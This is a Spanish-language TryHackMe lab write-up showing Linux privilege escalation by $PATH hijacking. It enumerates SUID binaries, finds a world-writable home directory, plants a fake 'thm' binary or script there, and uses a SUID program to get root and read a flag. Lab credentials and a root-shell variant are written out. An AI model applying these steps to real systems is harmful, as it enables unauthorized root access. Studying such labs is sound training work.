# PATH PrivEsc - TryHackMe

Sala de TryHackMe (Linux Privilege Escalation). IP: `10.65.179.54` — usuario `karen` / `Password1`.
Objetivo: escalar a **root** explotando la búsqueda de binarios en `$PATH` y leer `flag6.txt`.
Flag obtenida: `THM-736628929`.

## 1. Conexión

```bash
sshpass -p 'Password1' ssh karen@10.65.179.54
```

```bash
id
# uid=1001(karen) gid=1001(karen) groups=1001(karen)

echo $PATH
# /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
```

## 2. Enumeración — binarios SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

Además de los SUID estándar (`sudo`, `passwd`, `mount`…), aparece uno **no habitual**:

```
-rwsr-xr-x 1 root root 16712  /home/murdoch/test
```

## 3. Localizar el flag

```bash
find / -name "flag6*" 2>/dev/null
# /home/matt/flag6.txt

ls -la /home/matt/flag6.txt
# -rwx------ 1 ubuntu ubuntu 14  /home/matt/flag6.txt
```

No legible por `karen` → hace falta escalar a root.

## 4. La carpeta "extraña"

```bash
find / -writable -type d 2>/dev/null | grep -v -E "^/(proc|sys|dev)"
```

```
/run/user/1001
/tmp
/var/tmp
/var/crash
/home/murdoch      <-- la extraña
```

**¿Por qué es extraña?** es carpeta de **otro usuario**, propiedad de **root**, con permisos **777**:

```
drwxrwxrwx 5 root root 4096  /home/murdoch
```

Comprobación de que **ninguna** carpeta del `$PATH` es escribible:

```bash
for d in /usr/local/sbin /usr/local/bin /usr/sbin /usr/bin /sbin /bin \
         /usr/games /usr/local/games /snap/bin; do
    [ -w "$d" ] && echo "WRITABLE: $d" || echo "no: $d"
done
# todas responden "no"
```

## 5. Análisis del binario vulnerable

```bash
/home/murdoch/test
# sh: 1: thm: not found
```

Ejecuta `thm` **sin ruta absoluta**, así que consulta el `$PATH`. Junto a él:

```bash
cat /home/murdoch/thm.py
```

```python
/usr/bin/python3

import os
import sys

try:
    os.system("thm")
except:
    sys.exit()
```

Confirmado: `system("thm")` → la búsqueda depende del `$PATH` del usuario.

## 6. Explotación

**Paso 1 — binario malicioso en la carpeta escribible:**

```bash
cp /bin/bash /home/murdoch/thm
chmod +x /home/murdoch/thm
```

**Paso 2 — meter la carpeta la PRIMERA en el `$PATH`:**

```bash
export PATH=/home/murdoch:$PATH
```

**Paso 3 — ejecutar el SUID:**

```bash
/home/murdoch/test
```

El binario SUID corre como `root`, hace `system("thm")`, el shell resuelve `thm` contra
nuestro `$PATH` y lanza **nuestro** binario **con privilegios de root**.

**Paso 4 — leer el flag.** Como `test` no pasa argumentos, se usa un script que copia
el flag a una ruta legible:

```bash
printf '#!/bin/sh\ncp /home/matt/flag6.txt /tmp/flag6.out\nchmod 644 /tmp/flag6.out\n' \
  > /home/murdoch/thm
chmod +x /home/murdoch/thm

export PATH=/home/murdoch:$PATH
/home/murdoch/test

cat /tmp/flag6.out
# THM-736628929
```

Shell root directo (alternativa):

```bash
cp /bin/bash /home/murdoch/thm && chmod +x /home/murdoch/thm
export PATH=/home/murdoch:$PATH
/home/murdoch/test -p -c "id; cat /home/matt/flag6.txt"
```

## 7. Respuestas de la sala

| Pregunta | Respuesta |
| --- | --- |
| ¿Qué carpeta extraña tienes permiso de escritura? | `/home/murdoch` (777) |
| Explota `$PATH` para leer `flag6.txt` | `export PATH=/home/murdoch:$PATH` + `thm` falso + `/home/murdoch/test` |
| ¿Contenido de `flag6.txt`? | `THM-736628929` |

## 8. Limpieza

```bash
rm -f /home/murdoch/thm
# /tmp/flag6.out lo creó root y /tmp tiene sticky bit:
# reutilizar el propio exploit para borrarlo como root
printf '#!/bin/sh\nrm -f /tmp/flag6.out\n' > /home/murdoch/thm
chmod +x /home/murdoch/thm
export PATH=/home/murdoch:$PATH
/home/murdoch/test
rm -f /home/murdoch/thm
```

## 9. Lecciones aprendidas

- Un binario **SUID** que invoca comandos **sin ruta absoluta** = escalada a root si
  controlas un directorio del `$PATH`.
- `find / -writable -type d` filtrando `proc/sys/dev` es el paso clave para localizar
  esa carpeta inusual.
- `/tmp` casi nunca está en el `PATH` → hay que añadirla con `export PATH=/tmp:$PATH`.
- Los binarios SUID **no resetean el `$PATH`**: heredan el del usuario.
- Comprobar los permisos de `/home/*`: un `777` en casa de otro usuario es bandera roja.

Ver también: `Comando Rapido/Sudo y su.md` (sección 6) y
`Comando Rapido/PrivEsc Linux Kernel.md`.
